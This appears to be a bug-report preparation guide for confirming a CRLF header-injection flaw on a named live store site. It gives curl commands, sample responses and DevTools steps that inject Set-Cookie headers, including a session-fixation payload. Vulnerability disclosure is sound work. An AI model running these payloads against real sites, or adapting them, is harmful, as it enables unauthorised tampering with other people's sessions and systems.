# How to Find CRLF Injection in Response Headers

## 🔍 Quick Visual Guide

### What You're Looking For:
```
set-cookie: coffin=hi
```

This header should **NOT** appear in a normal response, but **DOES** appear when you inject the CRLF payload.

---

## Method 1: Command Line (Easiest) ✅

### Full Headers:
```bash
curl -I "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi"
```

**Look for this line:**
```
set-cookie: coffin=hi    ← HERE!
```

### Filtered (Shows ONLY the injected header):
```bash
curl -sI "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi" | grep -i "set-cookie"
```

**Output:**
```
set-cookie: coffin=hi
```

---

## Method 2: Browser Developer Tools

### Step-by-Step:

1. **Open Browser** (Chrome, Firefox, Edge, Safari)

2. **Open Developer Tools:**
   - Windows: `F12` or `Ctrl+Shift+I`
   - Mac: `Cmd+Option+I`

3. **Go to Network Tab:**
   - Click "Network" at the top of DevTools

4. **Paste URL in address bar:**
   ```
   https://store.defensedaily.com/%0aSet-Cookie:coffin=hi
   ```
   Press Enter

5. **Click on the first request** in the Network tab (usually shows as "defensedaily.com" or similar)

6. **Look at Response Headers:**
   - Scroll down to "Response Headers" section
   - Look for: `set-cookie: coffin=hi`

7. **Take Screenshot** for your bug report!

---

## What It Looks Like:

### In curl Output:
```
HTTP/2 302
server: nginx/1.25.3
date: Tue, 04 Nov 2025 00:39:30 GMT
content-type: text/html
content-length: 138
location: https://www.defensedaily.com/
set-cookie: coffin=hi          ← 🚨 THE INJECTED HEADER
x-frame-options: SAMEORIGIN
strict-transport-security: max-age=31536000
```

### In Browser DevTools:
```
Response Headers
├── server: nginx/1.25.3
├── date: Tue, 04 Nov 2025 00:39:30 GMT
├── location: https://www.defensedaily.com/
├── set-cookie: coffin=hi      ← 🚨 THE INJECTED HEADER
└── x-frame-options: SAMEORIGIN
```

---

## ⚡ Quick Test Commands

### Compare Normal vs Injected:

**1. Normal request (should show nothing):**
```bash
curl -sI "https://store.defensedaily.com/" | grep -i "set-cookie"
```
**Expected:** (no output)

**2. CRLF injection (should show injected header):**
```bash
curl -sI "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi" | grep -i "set-cookie"
```
**Expected:** `set-cookie: coffin=hi`

---

## 🎯 Why the Page Redirects But Still Vulnerable:

**You might see:**
- Browser redirects you to homepage ✅
- Page looks normal ✅
- No visible changes ✅

**But in the background:**
- Injected header was sent ✅
- Browser processed it ✅
- Cookie could be set ✅
- **Still exploitable!** ✅

**The redirect happens AFTER the headers are sent and processed!**

---

## 📝 For Your Bug Report:

Include this exact comparison:

```
Normal Request:
$ curl -sI "https://store.defensedaily.com/" | grep "set-cookie"
(no output)

CRLF Injection:
$ curl -sI "https://store.defensedaily.com/%0aSet-Cookie:coffin=hi" | grep "set-cookie"
set-cookie: coffin=hi

Conclusion: The injected header appears only when the CRLF
payload is present, confirming the vulnerability.
```

---

## 🔧 Testing Other Payloads:

Try these to strengthen your report:

```bash
# Test 1: Custom header
curl -sI "https://store.defensedaily.com/%0aX-Custom:injected" | grep "x-custom"

# Test 2: Multiple headers
curl -sI "https://store.defensedaily.com/%0aHeader1:val1%0aHeader2:val2" | grep -E "header1|header2"

# Test 3: Session fixation attempt
curl -sI "https://store.defensedaily.com/%0aSet-Cookie:sessionid=ATTACKER" | grep "sessionid"
```

---

## ✅ Checklist:

- [ ] Can see injected header in curl output
- [ ] Can see injected header in browser DevTools
- [ ] Compared normal vs injected request
- [ ] Took screenshots (optional but recommended)
- [ ] Tested multiple payloads
- [ ] Ready to submit bug report!
